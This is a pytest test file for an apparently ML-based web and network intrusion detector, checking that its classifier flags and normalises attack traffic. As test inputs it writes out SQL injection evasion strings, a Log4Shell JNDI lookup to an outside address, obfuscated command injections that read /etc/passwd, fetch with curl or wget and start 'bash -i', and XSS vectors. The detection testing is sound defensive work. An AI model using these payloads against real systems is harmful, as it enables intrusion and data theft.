import pytest

from neurawall.core.models import AnomalyScore, ThreatLabel
from neurawall.modules.flow_collector.generator import TrafficGenerator
from neurawall.modules.l7_classifier import L7Classifier, needs_tier3
from neurawall.modules.l7_classifier.detectors import injection
from tests.conftest import make_flow

EXPECTED = {
    "sql_injection": {ThreatLabel.SQL_INJECTION},
    "command_injection": {
        ThreatLabel.COMMAND_INJECTION,
        ThreatLabel.PATH_TRAVERSAL,
        ThreatLabel.TEMPLATE_INJECTION,
    },
    "dga": {ThreatLabel.DGA},
    "dns_tunnel": {ThreatLabel.DNS_TUNNEL},
    "c2_beacon": {ThreatLabel.C2_BEACON},
    "exfiltration": {ThreatLabel.EXFILTRATION},
    "tls_mismatch": {ThreatLabel.TLS_MISMATCH},
}


def top_malicious(cs):
    return {c.label for c in cs if c.label != ThreatLabel.BENIGN and c.confidence >= 0.7}


@pytest.mark.parametrize("scenario", sorted(EXPECTED))
def test_detection_rate_per_scenario(scenario):
    gen = TrafficGenerator(seed=21)
    clf = L7Classifier()
    flows = gen.scenario(scenario, 40)
    hits = sum(bool(top_malicious(clf.classify(f)) & EXPECTED[scenario]) for f in flows)
    assert hits / len(flows) >= 0.9, (scenario, hits, len(flows))


def test_benign_false_positive_rate():
    gen = TrafficGenerator(seed=22)
    clf = L7Classifier(rate_per_second=1e6)
    flows = [gen.benign() for _ in range(3000)]
    fps = [f for f in flows if top_malicious(clf.classify(f))]
    assert len(fps) / len(flows) < 0.001, [f.l7 for f in fps[:3]]


@pytest.mark.parametrize(
    "path",
    [
        "/p?id=1%2527%2520OR%25201%253D1--",  # double URL-encoded
        "/p?id=1/**/UNION/**/SELECT/**/pass/**/FROM/**/users",  # comment obfuscation
        "/p?id=1 UnIoN aLl SeLeCt null,null--",  # case mixing
    ],
)
def test_injection_evasion_variants(path):
    f = make_flow(http={"path": path, "user_agent": "Mozilla/5.0"})
    assert ThreatLabel.SQL_INJECTION in {c.label for c in L7Classifier().classify(f)}


def test_log4shell_template():
    f = make_flow(http={"path": "/?x=${jndi:ldap://198.51.100.1/a}"})
    labels = top_malicious(L7Classifier().classify(f))
    assert ThreatLabel.TEMPLATE_INJECTION in labels


def test_novel_when_tier1_confident_but_unexplained():
    f = make_flow()
    out = L7Classifier().classify(f, AnomalyScore(flow_id=f.flow_id, score=0.95, confidence=1.0))
    assert out[0].label == ThreatLabel.NOVEL
    assert needs_tier3(out, 0.4, 0.7)


def test_rate_limiting_sheds_load():
    clf = L7Classifier(rate_per_second=1)
    f = make_flow()
    results = [clf.classify(f) for _ in range(10)]
    assert sum(1 for r in results if not r) >= 7


def test_attributions_present_and_bounded():
    gen = TrafficGenerator(seed=2)
    for c in L7Classifier().classify(gen.scenario("sql_injection", 1)[0]):
        if c.label != ThreatLabel.BENIGN:
            assert c.attributions
            assert len(c.attributions) <= 8


@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        ("/s?q=&#60;script&#62;", "/s?q=<script>"),
        ("/s?q=&#x3c;b&#x3e;", "/s?q=<b>"),
        ("/s?next=javascript&colon;x", "/s?next=javascript:x"),
        ("/s?a=1&copy=2", "/s?a=1&copy=2"),  # no semicolon: not an entity, left alone
        ("/s?q=%26%2360%3Bscript", "/s?q=<script"),  # URL-encoded entity
        ("/i?id=\uff35\uff2e\uff29\uff2f\uff2e", "/i?id=union"),
        ("/i?id=1/*!50000UNION*/", "/i?id=1 union "),
        ("/i?id=1/*x*/or", "/i?id=1 or"),
        ("/x?q=${${lower:j}ndi:ldap://a}", "/x?q=${jndi:ldap://a}"),
        ("/x?q=${${::-j}${env:NOPE:-n}di:a}", "/x?q=${jndi:a}"),
    ],
)
def test_normalise_undoes_encodings(raw, expected):
    from neurawall.modules.l7_classifier.detectors.injection import normalise

    assert normalise(raw) == expected


@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        ("/p?h=1;c'a't /etc/passwd", "/p?h=1;cat /etc/passwd"),
        ('/p?h=1;w"h"o"a"mi', "/p?h=1;whoami"),
        ("/p?h=1;c\\at x", "/p?h=1;cat x"),
        ("/p?h=1%0awget x", "/p?h=1\nwget x"),
        ("/p?h=o'brien", "/p?h=obrien"),  # harmless: only command rules read this view
    ],
)
def test_shell_view_reads_words_like_a_shell(raw, expected):
    from neurawall.modules.l7_classifier.detectors.injection import shell_view

    assert shell_view(raw) == expected


@pytest.mark.parametrize(
    "path",
    [
        "/p?h=1%0acurl -s https://x.test/a",
        "/p?h=1%0aid",
        "/p?h=1%0abash -i",
        "/p?h=1%0d%0awhoami",
    ],
)
def test_newline_separated_commands(path):
    findings = injection.detect(make_flow(http={"path": path}))
    assert ThreatLabel.COMMAND_INJECTION in {f.label for f in findings}


@pytest.mark.parametrize(
    "path",
    [
        "/c?text=first%0Athen+id+like+to+add",
        "/c?text=see+you%0Acat",
        "/c?text=wget+is+a+tool%0Acurl+too",
    ],
)
def test_newlines_in_prose_are_not_commands(path):
    assert injection.detect(make_flow(http={"path": path})) == []


@pytest.mark.parametrize(
    ("path", "flagged"),
    [
        ("/i?id=1 OR 1=1", True),
        ("/i?id=1' OR 'a'='a", True),
        ("/i?id=1 AND x=x", True),
        ("/i?id=1 AND 1=2", True),
        ("/s?q=a=b or c=d", False),
        ("/s?q=red or blue=color", False),
    ],
)
def test_tautology_needs_an_always_true_or_false_comparison(path, flagged):
    labels = {f.label for f in injection.detect(make_flow(http={"path": path}))}
    assert (ThreatLabel.SQL_INJECTION in labels) is flagged


@pytest.mark.parametrize(
    ("path", "label"),
    [
        ("/greet?name=%7B%7B7%2B7%7D%7D", ThreatLabel.TEMPLATE_INJECTION),  # literal plus kept
        ("/greet?name=%257B%257B7%252B7%257D%257D", ThreatLabel.TEMPLATE_INJECTION),
        ('/s?q="><details open ontoggle=alert(1)>', ThreatLabel.XSS),
        ("/s?q=<svg/onbegin=alert(1)>", ThreatLabel.XSS),
        ("/s?q=' onclick=alert(1) x='", ThreatLabel.XSS),
    ],
)
def test_review_regressions_are_detected(path, label):
    assert label in {f.label for f in injection.detect(make_flow(http={"path": path}))}


def test_a_plus_in_the_raw_query_is_still_a_space():
    from neurawall.modules.l7_classifier.detectors.injection import normalise

    assert normalise("/s?q=union+select") == "/s?q=union select"
